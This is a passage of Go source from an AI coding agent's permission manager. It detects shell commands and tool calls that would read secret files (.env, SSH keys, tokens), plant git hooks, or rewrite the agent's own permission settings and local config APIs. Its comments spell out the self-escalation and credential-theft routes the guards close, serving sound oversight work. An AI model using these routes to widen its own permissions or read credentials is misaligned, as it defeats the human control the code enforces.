	if len(targets) == 0 {
		return nil
	}
	// The user unchecked the "secrets" concern in auto-permission settings:
	// .env-style secret material no longer Asks. auth.json, ~/.ssh and config
	// writes stay gated regardless.
	secretsRelaxed := pm.autoConfig.Load().ConcernRelaxed("secrets")
	for _, tgt := range targets {
		if sandboxSensitivePathRelaxed(tgt, writeTargets[tgt], secretsRelaxed) {
			pm.emitDebug("perm", fmt.Sprintf("sandbox sensitive ASK: command=%q", command))
			return &PermissionDecision{
				Level:   PermissionAsk,
				Request: bashPermissionRequest(args, command, "sandbox.sensitive", nil),
			}
		}
	}
	return nil
}

// sandboxSensitiveTargets returns the absolute, resolved target paths a command
// statically touches (path args + redirect targets), plus the subset of those
// targets that the command WRITES (or deletes). It mirrors the
// extractBashCommandPaths / parseShellCommandLine redirection logic so the
// carve-out catches the common read/write forms the matrix calls out (cat,
// redirect, tee, cp, editor).
//
// Read vs write matters for repo-metadata dirs (.git/, .github/workflows/):
// listing or reading them is ordinary repo inspection and must auto-allow in
// sandbox exactly as it does in normal mode, while writing into them (a
// planted .git/hooks/* or workflow) must still Ask, because the OS write-wall
// cannot constrain a mutation that stays inside the workdir. Secret material
// (.env, keys, certs) stays sensitive for reads too.
func sandboxSensitiveTargets(command, workDir string) (paths []string, writeTargets map[string]bool) {
	set := map[string]struct{}{}
	writeTargets = map[string]bool{}
	add := func(p string, write bool) {
		if p == "" || isAllowedDevicePath(p) {
			return
		}
		r := resolvePath(p, workDir)
		if _, ok := set[r]; !ok {
			set[r] = struct{}{}
			paths = append(paths, r)
		}
		if write {
			writeTargets[r] = true
		}
	}

	parsed, err := parseShellCommandLine(command)
	if err != nil {
		// Parse failure (unbalanced quotes, etc.): fall back to a flat,
		// unsplit scan so a malformed compound line still gets some
		// sensitive-path coverage rather than none. On a parse failure the
		// write-ness of each fragment cannot be established, so every target
		// is treated as a write — fail closed.
		fields := splitShellFields(command)
		if len(fields) > 0 {
			for _, p := range extractBashCommandPaths(fields[0], fields) {
				add(p, true)
			}
		}
		return paths, writeTargets
	}
	// Extract per fragment, not from a flat re-split of the whole compound
	// line: a single splitShellFields(command) pass would hand every word
	// from every `;`/`|`-separated sub-command to extractBashCommandPaths
	// under the FIRST sub-command's prefix, misapplying that prefix's
	// argument-skipping rules (e.g. grep's pattern-arg skip) to unrelated
	// commands' words and mixing their path args together.
	for _, cmd := range parsed {
		// Redirection targets are writes (>> file, > file, teardown creates).
		for _, r := range cmd.redirections {
			add(r, true)
		}
		if len(cmd.cmdWords) == 0 {
			continue
		}
		prefix := cmd.cmdWords[0]
		positions := extractBashCommandPaths(prefix, cmd.cmdWords)
		writePositions := writePositionalIndexes(prefix, cmd.cmdWords, positions)
		for i, p := range positions {
			add(p, writePositions[i])
		}
	}
	return paths, writeTargets
}

// writePositionalIndexes reports, for the positional path args returned by
// extractBashCommandPaths, which ones the command writes or deletes.
//
// Fail-closed: a target is treated as written unless the command is provably
// read-only over its path arguments (commandReadsPathsOnly) or is a known
// copy-like form whose only written arg is the destination. An unrecognized
// command (truncate, dd, chmod, a custom script) therefore marks every path it
// names as a write, so a repo-metadata target cannot slip through the
// sandbox carve-out on the strength of an unknown command name.
func writePositionalIndexes(prefix string, fields, positions []string) []bool {
	writes := make([]bool, len(positions))
	if len(positions) == 0 {
		return writes
	}
	// Copy-like commands: the destination (last positional) is the write;
	// earlier positionals are sources. extractBashCommandPaths preserves
	// argument order, so the final entry is the destination.
	switch prefix {
	case "cp", "install", "ln":
		writes[len(positions)-1] = true
		return writes
	case "mv":
		// mv deletes its sources as well as writing the destination, so
		// every positional is a write/delete target.
		for i := range writes {
			writes[i] = true
		}
		return writes
	}
	// Provably read-only over its path args → no writes.
	if commandReadsPathsOnly(prefix, fields) {
		return writes
	}
	// Unknown or write-capable: fail closed.
	for i := range writes {
		writes[i] = true
	}
	return writes
}

// commandReadsPathsOnly reports whether a single shell fragment provably only
// reads the path arguments it names (never writes, truncates or deletes them).
// It is deliberately conservative: false for anything not positively known to
// be read-only, so the sandbox carve-out fails closed.
func commandReadsPathsOnly(prefix string, fields []string) bool {
	bin := filepath.Base(prefix)
	// find/fd are read-only unless they can run a subprocess or delete.
	switch bin {
	case "find":
		for _, f := range fields[1:] {
			if findUnsafeFlags[f] {
				return false
			}
		}
		return true
	case "fd":
		for _, f := range fields[1:] {
			if fdUnsafeFlags[f] {
				return false
			}
		}
		return true
	// sed/awk are filters unless in-place editing is requested.
	case "sed", "awk":
		for _, f := range fields[1:] {
			if f == "-i" || strings.HasPrefix(f, "-i") || f == "--in-place" {
				return false
			}
		}
		return true
	case "git":
		idx := gitSubcommandIndex(fields)
		if idx == -1 {
			return false
		}
		return gitReadOnlyPathSubcommands[fields[idx]]
	}
	// Capability catalog: anything classed read-only.
	for _, cap := range commandCapabilities {
		if cap.Behavior != commandReadOnly {
			continue
		}
		if slices.Contains(cap.Aliases, bin) ||
			slices.Contains(cap.UnixAliases, bin) ||
			slices.Contains(cap.WindowsAliases, bin) {
			return true
		}
	}
	return false
}

// gitReadOnlyPathSubcommands are git subcommands that only read the repository
// and never write a path they name. `config`, `branch`, `remote`, `add`,
// `commit`, and the rest of the mutating families are intentionally excluded
// (e.g. `git config --file .git/config <k> <v>` names a path it writes).
var gitReadOnlyPathSubcommands = map[string]bool{
	"status": true, "log": true, "diff": true, "show": true, "blame": true,
	"rev-parse": true, "ls-files": true, "ls-tree": true, "ls-remote": true,
	"reflog": true, "shortlog": true, "cat-file": true, "check-ignore": true,
	"grep": true, "name-rev": true, "for-each-ref": true, "rev-list": true,
	"describe": true, "count-objects": true, "fsck": true,
}

// sandboxSensitivePath classifies a resolved path against the sandbox sensitive
// set. isWrite distinguishes write-only entries (config dir) from
// read-or-write entries (auth.json, ~/.ssh, .env).
func sandboxSensitivePath(resolved string, write bool) bool {
	return sandboxSensitivePathRelaxed(resolved, write, false)
}

// sandboxSensitivePathRelaxed is sandboxSensitivePath with the secret-material
// rule (.env, keys, certs, .netrc, .aws/) switchable off by the user's relaxed
// "secrets" concern. Every other rule is unconditional.
func sandboxSensitivePathRelaxed(resolved string, write, secretsRelaxed bool) bool {
	if resolved == "" {
		return false
	}
	clean := filepath.Clean(resolved)

	// ocode's global config dir: write-only for the self-escalation guard
	// (config writes guard self-granting a permission rule). The shared data
	// dir (~/.local/share/opencode, including project/**) is intentionally NOT
	// sensitive: sandboxed bash has full OS-level access there, and only
	// auth.json, the browser login-state tree and the cloud connector store
	// stay protected via the rules below.
	if write {
		if cfgDir, err := paths.GlobalConfigDir(); err == nil && pathUnderRoot(clean, cfgDir) {
			return true
		}
	}

	// auth.json / auth.profiles.json, wherever they live (always read-or-write).
	// auth.profiles.json is the ocode-only per-profile credentials sidecar
	// (internal/auth.ProfileAuthPath) — same sensitivity class as auth.json,
	// just a different basename. Sync snapshots, the sync token and atomic
	// write temp files carry the same secrets, so guard those too.
	if base := filepath.Base(clean); base == "auth.json" || base == "auth.profiles.json" {
		return true
	}
	if dataDir, err := paths.GlobalDataDir(); err == nil && pathUnderRoot(clean, filepath.Join(dataDir, "sync")) {
		return true
	}
	if strings.HasSuffix(clean, ".sync-tmp") {
		return true
	}

	// The cloud connector store (OAuth tokens and static storage keys) in the
	// data dir: read or write, and not relaxed by the secrets concern, because
	// the model must never read a token or rewrite its own connection.
	if isCloudConnectorPath(clean) {
		return true
	}

	// The browser login-state directory (cookies + storage of a remote browser):
	// read or write, and not relaxed by the secrets concern, because the model
	// must never see or alter a login state.
	if isLoginStatePath(clean, "") {
		return true
	}

	// ~/.ssh reads or writes.
	if home, err := os.UserHomeDir(); err == nil {
		if sshRoot := filepath.Join(home, ".ssh"); pathUnderRoot(clean, sshRoot) {
			return true
		}
	}

	// Secret material (.env, .netrc, .npmrc, .pypirc, SSH key filenames,
	// cert/key files, .aws/) is sensitive on READ or write: a read can
	// exfiltrate a credential, which the OS write-wall cannot prevent.
	if !secretsRelaxed && isSecretMaterialPath(clean) {
		return true
	}

	// Repo-metadata dirs (.git/, .github/workflows/) are sensitive on WRITE
	// only. A planted .git/hooks/* or workflow runs arbitrary code on the next
	// git command / CI run, and stays inside the workdir so the OS write-wall
	// is blind to it — hence the Ask. Reading or listing them (ls .git/,
	// cat .git/config, ls .github/workflows/) leaks no credential and is
	// deterministic-allow in normal mode, so it must not Ask in sandbox either.
	if isRepoMetadataPath(clean) {
		return write
	}
	return false
}

// localAPIGuardReaches reports whether the local-API guard may ask for toolName.
// The guard only turns an allow into an ask: a tool the user denied keeps its
// deny, and locked mode keeps refusing every tool it does not permit (so a
// locked browser navigation stays a deny, not an ask a judge could approve).
func (pm *PermissionManager) localAPIGuardReaches(toolName string) bool {
	if pm.Check(toolName) == PermissionDeny {
		return false
	}
	return pm.mode != PermissionModeLocked || isReadOnlyTool(toolName)
}

// localAPIEscalation reports whether a webfetch call, or a browser navigation,
// targets a loopback route the agent must not drive (isPermissionAPIPath: the
// permission, config, file, filesystem and database APIs). Those tools reach
// the local server without a shell, so this is their half of the guard that
// bash gets in decideSingleCommand. It sits in Decide above the mode shortcuts,
// the localhost allow and the webfetch domain cache, so none of them can pass
// such a request.
func localAPIEscalation(toolName string, args json.RawMessage) (PermissionDecision, bool) {
	if toolName != "webfetch" && toolName != "browser" {
		return PermissionDecision{}, false
	}
	var params struct {
		Action string `json:"action"`
		URL    string `json:"url"`
	}
	if err := json.Unmarshal(args, &params); err != nil || params.URL == "" {
		return PermissionDecision{}, false
	}
	// A browser URL only matters when it is opened; a click or a read names no route.
	if toolName == "browser" && params.Action != "navigate" && params.Action != "open" {
		return PermissionDecision{}, false
	}
	if !isLocalhostURL(params.URL) || !isPermissionAPIPath(params.URL) {
		return PermissionDecision{}, false
	}
	return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
		ToolName: toolName, Args: args, Command: params.URL, Scope: PermissionScopeTool,
		Rule: "permission.escalation",
	}}, true
}

// isPermissionEscalation reports whether a bash command could silently widen
// the agent's own permissions and must therefore never auto-allow in ANY mode
// (INDEX Decision 8; wired above the YOLO/sandbox shortcuts in Decide). It
// returns true when the command WRITES to a permission-defining target
// (project/.ocode/settings.json, .claude/settings.json, ocode global config
// permissions, allowlist/config files feeding extra_allowed_paths / allow-
// deny rules) or makes a loopback request to the local /api/permissions* API or
// any /api/config/* route (which would flip the mode, rules, judge models,
// judge rubrics or writable roots directly).
//
// Static only: a write hidden inside an interpreter (`python -c`) is a
// documented residual (Part 04) — the OS write-wall can't stop it either since
// the file lives in a writable root, so config edits belong outside sandbox.
func (pm *PermissionManager) isPermissionEscalation(command string) bool {
	return pm.escalationWriteTarget(command, pm.relBase()) || permissionApiLoopback(command) || peerControlReach(command)
}

// peerControlReach reports whether a bash command reaches the peer control
// plane: starting `ocode mcp serve` (an outside agent then drives live sessions
// through the socket, including their pending asks), or naming a peer socket
// under the peers directory. Both are asks in every mode, like a write to a
// permission file. Each command of a compound line is peeled by
// effectiveCommandWords, so env, sudo and cd && wrappers are covered. A line
// that does not parse falls back to a raw token scan, so it still asks.
// `ocode session ...` and `ocode mcp list` do not match.
func peerControlReach(command string) bool {
	fields := splitShellFields(command)
	for _, f := range fields {
		if strings.Contains(f, "peers/") && strings.Contains(f, ".sock") {
			return true
		}
	}
	parsed, err := parseShellCommandLine(command)
	if err != nil {
		for i := range fields {
			if ocodeMCPServeAt(fields[i:]) {
				return true
			}
		}
		return false
	}
	for _, cmd := range parsed {
		for _, words := range effectiveCommandWords(cmd.cmdWords) {
			if ocodeMCPServeAt(words) {
				return true
			}
		}
	}
	return false
}

// ocodeMCPServeAt reports whether words start with `ocode mcp serve`, where
// ocode may be a path (its basename is compared).
func ocodeMCPServeAt(words []string) bool {
	return len(words) >= 3 &&
		filepath.Base(strings.Trim(words[0], "\"'")) == "ocode" &&
		words[1] == "mcp" && words[2] == "serve"
}

func (pm *PermissionManager) escalationWriteTarget(command, workDir string) bool {
	parseTarget := command
	if header, _ := extractHeredocs(command); len(header) > 0 {
		parseTarget = header
	}
	parsed, err := parseShellCommandLine(parseTarget)
	if err != nil {
		return false
	}
	for _, cmd := range parsed {
		// A write must be present: redirection target(s) mean a write.
		if len(cmd.redirections) == 0 {
			continue
		}
		for _, r := range cmd.redirections {
			if isAllowedDevicePath(r) {
				continue
			}
			resolved := resolvePath(r, workDir)
			if isPermissionConfigTarget(resolved) {
				return true
			}
		}
	}
	// Additionally check path-arg tools that write: cp/touch/mv/install,
	// tee, and source editors target a file as a positional argument.
	fields := splitShellFields(parseTarget)
	if len(fields) > 0 {
		switch fields[0] {
		case "cp", "mv", "touch", "install", "vim", "vi", "nano", "sed", "ed", "tee":
			cmdPaths := extractBashCommandPaths(fields[0], fields)
			for _, p := range cmdPaths {
				if isPermissionConfigTarget(resolvePath(p, workDir)) {
					return true
				}
			}
			// cp, mv and install into a directory write <dir>/<source base name>, so
			// `cp storage-connectors.json <root>/.ocode/` names no connector path
			// directly. Join each source's base name onto the destination and check
			// it with the connector predicate alone.
			if isCopyLike := fields[0] == "cp" || fields[0] == "mv" || fields[0] == "install"; isCopyLike && len(cmdPaths) >= 2 {
				dst := resolvePath(cmdPaths[len(cmdPaths)-1], workDir)
				for _, src := range cmdPaths[:len(cmdPaths)-1] {
					if isCloudConnectorPath(filepath.Join(dst, filepath.Base(src))) {
						return true
					}
				}
			}
		}
	}
	// curl -c/--cookie-jar writes the cookie jar to a file, so a permission-defining
	// file named there is a write. Both the next-word and the attached forms count.
	for _, cmd := range parsed {
		for _, words := range effectiveCommandWords(cmd.cmdWords) {
			if len(words) == 0 || filepath.Base(strings.Trim(words[0], "\"'")) != "curl" {
				continue
			}
			jars := curlCookieJarValueIndexes(words)
			for i, w := range words {
				candidates := []string{}
				if jars[i] {
					candidates = append(candidates, w)
				}
				if file, ok := curlCookieJarAttached(w); ok {
					candidates = append(candidates, file)
				}
				for _, p := range candidates {
					if isPermissionConfigTarget(resolvePath(p, workDir)) {
						return true
					}
				}
			}
		}
	}
	// Directory-aware write targets (cd, copy into a folder, -t, relative paths
	// after cd): only ever adds asks. See writesPermissionFile.
	return writesPermissionFile(parsed, workDir)
}

// isPermissionConfigTarget reports whether a resolved path is a permission-
// defining target the agent must not silently rewrite.
func isPermissionConfigTarget(resolved string) bool {
	if resolved == "" {
		return false
	}
	base := filepath.Base(resolved)
	dirBase := filepath.Base(filepath.Dir(resolved))

	// Project .ocode/settings.json and .claude/settings.json (anywhere in tree).
	if base == "settings.json" && (dirBase == ".ocode" || dirBase == ".claude") {
		return true
	}
	// ocode global config files (config dir) that gate permissions/allowlist.
	if cfgDir, err := paths.GlobalConfigDir(); err == nil && pathUnderRoot(resolved, cfgDir) {
		switch base {
		case "ocodeconfig.json", "opencode.json", "autopermission-prompt.md", "smartpermission-prompt.md", "storage-connectors.json":
			return true
		}
	}
	// Velo's per-project watcher settings live in the global DATA dir. A write
	// here can enable a watcher or repoint its binary at an executable the agent
	// can replace, so it is permission-defining like the config-dir files above.
	if dataDir, err := paths.GlobalDataDir(); err == nil && base == "velo.json" && pathUnderRoot(resolved, dataDir) {
		return true
	}
	// Cloud connector state (OAuth tokens, static storage keys) in the global
	// data dir is permission-defining for the bash route too: a write asks in
	// every mode, as the write-tool guard does.
	if isCloudConnectorPath(resolved) {
		return true
	}
	// .claude/settings.json anywhere is a deny-rule source.
	if filepath.Clean(resolved) != "" && base == "settings.json" && dirBase == ".claude" {
		return true
	}
	// Claude Code's per-project auto-memory dir is read-only for ocode:
	// PromptFragment injects its MEMORY.md index into the prompt, so a
	// silent rewrite would also steer future turns. Any write under
	// <claudeConfigDir>/projects/<enc>/memory asks instead.
	if isClaudeCodeMemoryTarget(resolved) {
		return true
	}
	// The desktop shell's port file is the port the loopback proof trusts, so a
	// write asks in every mode, as the write-tool guard does.
	if isDesktopPortTarget(resolved) {
		return true
	}
	return false
}

// isDesktopPortTarget reports whether resolved is the desktop shell's port file
// (paths.DesktopPortPath). The shell listens on the port it names and the numeric
// proof trusts that read, so a silent rewrite would redirect a proven loopback
// request. Both sides are symlink-resolved, and compared case-insensitively where
// the platform folds case, so a symlink to the file or a case variant is caught.
func isDesktopPortTarget(resolved string) bool {
	portPath, err := paths.DesktopPortPath()
	if err != nil {
		log.Printf("permission: resolve desktop port path: %v", err)
		return false
	}
	if canonical, ok := resolveForScopeCheck(portPath); ok {
		portPath = canonical
	}
	if canonical, ok := resolveForScopeCheck(resolved); ok {
		resolved = canonical
	}
	return cloudNameEqual(resolved, portPath, loginStateCaseFold())
}

// isClaudeCodeMemoryTarget reports whether resolved is inside Claude Code's
// per-project memory tree (<claudeConfigDir>/projects/<enc>/memory/...),
// which ocode injects read-only. Matching on the path shape (not the
// encoded segment) keeps the guard encoder-independent.
func isClaudeCodeMemoryTarget(resolved string) bool {
	cfgDir, err := paths.ClaudeConfigDir()
	if err != nil || cfgDir == "" {
		return false
	}
	// Canonicalize BOTH sides the same way (symlinks, e.g. /var ->
	// /private/var on macOS), or the Rel below escapes whenever exactly
	// one side was resolved — the write-tool route resolves its target,
	// the bash route passes a raw path.
	if canonical, ok := resolveForScopeCheck(cfgDir); ok {
		cfgDir = canonical
	}
	if canonical, ok := resolveForScopeCheck(resolved); ok {
		resolved = canonical
	}
	rel, err := filepath.Rel(cfgDir, resolved)
	if err != nil || rel == "." || strings.HasPrefix(rel, ".."+string(filepath.Separator)) {
		return false
	}
	parts := strings.Split(filepath.ToSlash(rel), "/")
	return len(parts) >= 3 && parts[0] == "projects" && parts[2] == "memory"
}

// veloConfigToolNames are the write-capable tools whose target can be the
// per-user velo setting. The velo, Claude-memory and cloud-connector guards all
// resolve targets through it. apply_patch names its files inside patchText, which
// is why the guard resolves every path the call names instead of one argument;
// format is included because a configured formatter rewrites the file in place.
// The media tools write their result to output_path, which the guards must see,
// so they are listed too.
var veloConfigToolNames = map[string]bool{
	"write": true, "edit": true, "multiedit": true, "multi_file_edit": true,
	"replace_lines": true, "delete": true, "apply_patch": true, "format": true,
	"imagegen": true, "audiogen": true, "videogen": true,
}

// veloConfigWriteTarget returns the resolved target when a write-capable tool
// call would write <GlobalDataDir>/velo.json, or "". Every path the call names
// (path/file_path, multi_file_edit edits[].path, apply_patch file headers) is
// resolved through the same helpers the login-state guard uses, so no parser is
// duplicated and a `*** Update File:`/`*** Add File:` form is not missed.
func (pm *PermissionManager) veloConfigWriteTarget(toolName string, args json.RawMessage) string {
	if !veloConfigToolNames[toolName] {
		return ""
	}
	cfgPath, err := config.VeloConfigPath()
	if err != nil || cfgPath == "" {
		return ""
	}
	cfgResolved, ok := resolveForScopeCheck(cfgPath)
	if !ok {
		return ""
	}
	return pm.writeToolTargetMatching(toolName, args, func(resolved string) bool {
		return resolved == cfgResolved || (runtime.GOOS == "windows" && strings.EqualFold(resolved, cfgResolved))
	})
}

// claudeMemoryWriteTarget returns the resolved target when a write-capable
// tool call would write inside Claude Code's per-project memory tree, or "".
func (pm *PermissionManager) claudeMemoryWriteTarget(toolName string, args json.RawMessage) string {
	return pm.writeToolTargetMatching(toolName, args, isClaudeCodeMemoryTarget)
}

// writeToolTargetMatching returns the resolved path of the first path a
// write-capable tool call names (path/file_path, multi_file_edit edits[].path,
// apply_patch file headers) that match accepts, or "". It is the one loop behind
// the velo, Claude-memory and cloud-connector write guards, so every spelling is
// normalized the same way: a leading ~ is expanded and a trailing ":L"/":L-M"
// line reference is stripped, as the file tools do, before the symlink-aware
// scope resolution. Comparing the literal argument would let a `~`-prefixed or
// `:5`-suffixed write slip past a guard even though the tool writes the real file.
func (pm *PermissionManager) writeToolTargetMatching(toolName string, args json.RawMessage, match func(resolved string) bool) string {
	if !veloConfigToolNames[toolName] {
		return ""
	}
	// The candidates are checked whatever ok says: a syntax error yields none, and
	// a wrong-type field still leaves the other paths decoded.
	candidates, _ := loginStateToolPaths(toolName, args)
	for _, p := range candidates {
		p = strings.TrimSpace(p)
		if p == "" {
			continue
		}
		target := tool.StripLineRef(resolvePath(p, pm.effectiveActiveWorkDir()))
		resolved, ok := resolveForScopeCheck(target)
		if !ok {
			continue
		}
		if match(resolved) {
			return resolved
		}
	}
	return ""
}

// cloudConnectorRoots returns the absolute forms the cloud-connector guard
// matches under: the cloud-connectors directory and the two unscoped connector
// files at the data dir root, each lexical and symlink-resolved (the same two
// forms loginStateRoots returns for its directory). It returns nil when the
// data dir cannot be resolved.
func cloudConnectorRoots() []string {
	dataDir, err := paths.GlobalDataDir()
	if err != nil {
		return nil
	}
	ccDir, err := config.CloudConnectorsDir()
	if err != nil {
		return nil
	}
	candidates := []string{ccDir}
	for _, name := range cloudConnectorFileNames {
		candidates = append(candidates, filepath.Join(dataDir, name))
	}
	var roots []string
	for _, p := range candidates {
		clean := filepath.Clean(p)
		roots = append(roots, clean)
		if r, ok := resolveForScopeCheck(clean); ok && r != clean {
			roots = append(roots, r)
		}
	}
	return roots
}

// cloudConnectorFileNames are the two connector file base names. They name the
// unscoped copies at the data dir root, and the project-local legacy copies
// (<root>/.ocode/<name>) that config migrates into the store on first read or
// save. The store roots, the legacy matcher and the sandbox carve-out all read
// the names from this one list.
var cloudConnectorFileNames = []string{"storage-connectors.json", "cloudconnect-secrets.enc"}

// isCloudConnectorPath reports whether resolved is the cloud-connectors
// directory or anything beneath it, one of the two unscoped connector files, or
// a project-local legacy connector file (isLegacyCloudConnectorFile). It uses the
// login-state guard's resolved matcher and case fold, so the same spellings
// (macOS /var vs /private/var, a symlinked data dir, darwin and windows case) are
// caught. A sibling such as cloud-connectors-old is not under the directory,
// because the match requires a path separator.
func isCloudConnectorPath(resolved string) bool {
	if loginStateResolvedHitFold(resolved, cloudConnectorRoots(), loginStateCaseFold()) {
		return true
	}
	return isLegacyCloudConnectorFile(resolved)
}

// isLegacyCloudConnectorFile reports whether resolved is <any dir>/.ocode/<name>
// for one of cloudConnectorFileNames. config moves such a file into the store on
// first read or save, so a write to it writes the store, in any project. The
// name and the .ocode parent are compared with the login-state case fold, on the
// cleaned path and on its symlink-resolved form.
func isLegacyCloudConnectorFile(resolved string) bool {
	if resolved == "" || !filepath.IsAbs(resolved) {
		return false
	}
	fold := loginStateCaseFold()
	cands := []string{filepath.Clean(resolved)}
	if r, ok := resolveForScopeCheck(resolved); ok && r != cands[0] {
		cands = append(cands, r)
	}
	for _, c := range cands {
		if !cloudNameEqual(filepath.Base(filepath.Dir(c)), ".ocode", fold) {
			continue
		}
		for _, name := range cloudConnectorFileNames {
			if cloudNameEqual(filepath.Base(c), name, fold) {
				return true
			}
		}
	}
	return false
}

// cloudNameEqual compares one path element, ignoring case when fold is set.
func cloudNameEqual(a, b string, fold bool) bool {
	if fold {
		return strings.EqualFold(a, b)
	}
	return a == b
}

// isPermissionAPIPath reports whether a URL token's path names a route the
// agent must not drive on the local server: anything under /api/permissions,
// /api/config/ (the model, judge rubrics, prompts, writable roots, discovery
// and every other config route), /api/upstash/ (Upstash Box accounts: adding
// one or repointing the default backend changes where the agent's work runs
// and stores its API key), /api/velo, /api/mcp (MCP reload starts the commands
// a project's MCP config declares, and enable/disable changes the agent's tool
// set), or /api/files, /api/fs and /api/db (the UI file, filesystem and
// database APIs read any path the server can read, outside the agent's project
// scope, so a loopback GET of /api/files/content is a read the agent is not
// given). Those routes decide the agent's own guards or read outside its
// scope, so the prefixes are broad on purpose: an over-ask on a loopback GET
// of /api/config/model costs one prompt, an under-ask lets the agent rewrite
// its own rubric, run a server or read /etc/passwd.
//
// The path is read from the raw token, not from a decoded parse, and cleaned
// the way the server's router would see it: percent-encoding is refused
// outright (a loopback path with '%' has no legitimate agent use, and a route
// spelled "/api/%70ermissions" cannot be proven to be a different route),
// dot-segments and doubled slashes are collapsed, and the match is
// case-folded. It matches the path only; the caller still proves the host is
// loopback.
func isPermissionAPIPath(t string) bool {
	raw := rawURLPathToken(strings.Trim(t, `'"`))
	if raw == "" {
		return false
	}
	if strings.Contains(raw, "%") {
		return true
	}
	return permissionAPIRoute(path.Clean(strings.ToLower(raw)))
}

// permissionAPIRoute matches a cleaned, lower-cased request path. The local
// server proxies the same API to a saved remote host under /api/remote/{host}/,
// so the remainder after the host is checked as its own route.
func permissionAPIRoute(clean string) bool {
	if rest, ok := strings.CutPrefix(clean, "/api/remote/"); ok {
		i := strings.IndexByte(rest, '/')
		return i >= 0 && permissionAPIRoute(rest[i:])
	}
	return strings.HasPrefix(clean, "/api/permissions") ||
		strings.HasPrefix(clean, "/api/files") ||
		clean == "/api/fs" ||
		strings.HasPrefix(clean, "/api/fs/") ||
		clean == "/api/db" ||
		strings.HasPrefix(clean, "/api/db/") ||
		clean == "/api/config" ||
		strings.HasPrefix(clean, "/api/config/") ||
		clean == "/api/upstash" ||
		strings.HasPrefix(clean, "/api/upstash/") ||
		clean == "/api/velo" ||
		strings.HasPrefix(clean, "/api/velo/") ||
		clean == "/api/mcp" ||
		strings.HasPrefix(clean, "/api/mcp/")
}

// rawURLPathToken returns the undecoded path of a URL-like token: the text
// after the scheme and authority, cut at the first '?' or '#'. It returns ""
// when the token has no path. It does not use net/url, which rejects inputs
// this guard must still judge (a bad percent escape, a shell-expanded port).
func rawURLPathToken(t string) string {
	_, p := splitRawURLToken(t)
	return p
}

// splitRawURLToken splits a URL-like token into its raw authority and its raw
// path, both undecoded and cut before any query or fragment. The path is ""
// when the token has none. The authority is everything between the scheme and
// the first '/', '?' or '#', so it keeps userinfo and a bracketed IPv6 literal.
func splitRawURLToken(t string) (authority, rawPath string) {
	s := t
	if i := strings.Index(s, "://"); i >= 0 {
		s = s[i+3:]
	}
	i := strings.IndexAny(s, "/?#")
	if i < 0 {
		return s, ""
	}
	authority = s[:i]
	if s[i] != '/' {
		return authority, ""
	}
	rawPath = s[i:]
	if j := strings.IndexAny(rawPath, "?#"); j >= 0 {
		rawPath = rawPath[:j]
	}
	return authority, rawPath
}

// stripOneBracketPair removes the one matching pair of brackets around a
// bracketed IPv6 literal at the start of s, so "[::1]:4096/x" reads as
// "::1:4096/x". Brackets anywhere else are left in place, because they are
// glob characters.
func stripOneBracketPair(s string) string {
	if !strings.HasPrefix(s, "[") {
		return s
	}
	j := strings.IndexByte(s, ']')
	if j < 1 {
		return s
	}
	return s[1:j] + s[j+1:]
}

// urlMetacharSet holds the characters that a shell or curl can expand or glob
// before the request is sent. curl expands {} and [] itself. The shell expands
// $ and backticks, and * and ? by filename globbing. A backslash can escape a
// delimiter. Any of them in a URL can change the host or the path the request
// reaches, so the URL cannot be judged as written.
const urlMetacharSet = "{}[]$`*?\\"

// urlMetacharIn reports whether a URL part, after its one literal IPv6 bracket
// pair is removed, holds a character that can change where the request goes.
func urlMetacharIn(s string) bool {
	return strings.ContainsAny(stripOneBracketPair(s), urlMetacharSet)
}

// isWholeWordExpansion reports whether a word is a bare shell expansion ("$U",
// "${U}", "$(cmd)" or a backtick command). Its value is unknown until the shell
// runs, so as the URL argument it may be the whole request.
func isWholeWordExpansion(word string) bool {
	t := strings.Trim(word, `"'`)
	return strings.HasPrefix(t, "$") || strings.HasPrefix(t, "`")
}

// curlValueOptions are curl's options that take a value in the next word, the
// long spellings. Each value is data or a destination, never a URL position.
// httpie (http, https) reads the same flags.
var curlValueOptions = map[string]bool{
	"--output": true, "--header": true, "--data": true, "--data-raw": true,
	"--data-binary": true, "--data-urlencode": true, "--json": true, "--user": true,
	"--user-agent": true, "--referer": true, "--config": true, "--write-out": true,
	"--upload-file": true, "--cookie": true, "--cookie-jar": true, "--request": true,
	"--proxy": true, "--preproxy": true, "--resolve": true, "--connect-to": true,
	"--max-time": true, "--retry": true, "--retry-delay": true, "--interface": true,
	"--dns-servers": true, "--cert": true, "--key": true, "--cacert": true,
	"--form": true, "--range": true, "--limit-rate": true, "--proxy-user": true,
	"--data-ascii": true, "--oauth2-bearer": true,
}

// curlValueShortOptions are curl's single-letter options that take a value. In
// a bundle, the value is the next word when the letter is the bundle's last.
const curlValueShortOptions = "oHxuAeKdXwTbcmEFrUyz"

// wgetValueOptions are wget's options that take a value, in both spellings.
var wgetValueOptions = map[string]bool{
	"--output-document": true, "--output-file": true, "--append-output": true,
	"--user-agent": true, "--referer": true, "--header": true, "--post-data": true,
	"--post-file": true, "--directory-prefix": true, "--tries": true, "--timeout": true,
	"--wait": true, "--execute": true, "--input-file": true, "--user": true,
	"--password": true, "--limit-rate": true, "--load-cookies": true,
	"--save-cookies": true, "--certificate": true, "--private-key": true,
	"--ca-certificate": true, "--proxy-user": true, "--proxy-password": true,
}

// wgetValueShortOptions are wget's single-letter options that take a value.
const wgetValueShortOptions = "OoeUPtTwiaARXlQBD"

// httpieValueOptions are httpie's options that take a value in the next word.
// httpie reads -b and --json as flags, so they are not in this table.
var httpieValueOptions = map[string]bool{
	"--auth": true, "--auth-type": true, "--output": true, "--print": true,
	"--style": true, "--session": true, "--session-read-only": true, "--timeout": true,
	"--proxy": true, "--verify": true, "--cert": true, "--cert-key": true,
	"--pretty": true, "--format-options": true, "--response-charset": true,
	"--response-mime": true, "--max-redirects": true, "--max-headers": true,
	"--ssl": true, "--ciphers": true,
}

// httpieValueShortOptions: a --auth, A --auth-type, o --output, p --print, s --style, P --history-print take a value; S --stream and b --body are flags (httpie docs confirm a, A, p, S; o, s, P are from httpie's option list).
const httpieValueShortOptions = "aAopsP"

// optionTakesNextWord reports whether an option word consumes the next word as
// its value, for the client's own option table. A long option with "=value"
// carries its value itself. A bundle takes the next word only when a
// value-taking letter is its last letter, and otherwise the rest of the bundle
// is that letter's value. An unknown client takes no value, so it never skips a
// following expansion.
func optionTakesNextWord(client, opt string) bool {
	var longSet map[string]bool
	var shortSet string
	switch client {
	case "curl":
		longSet, shortSet = curlValueOptions, curlValueShortOptions
	case "wget":
		longSet, shortSet = wgetValueOptions, wgetValueShortOptions
	case "http", "https":
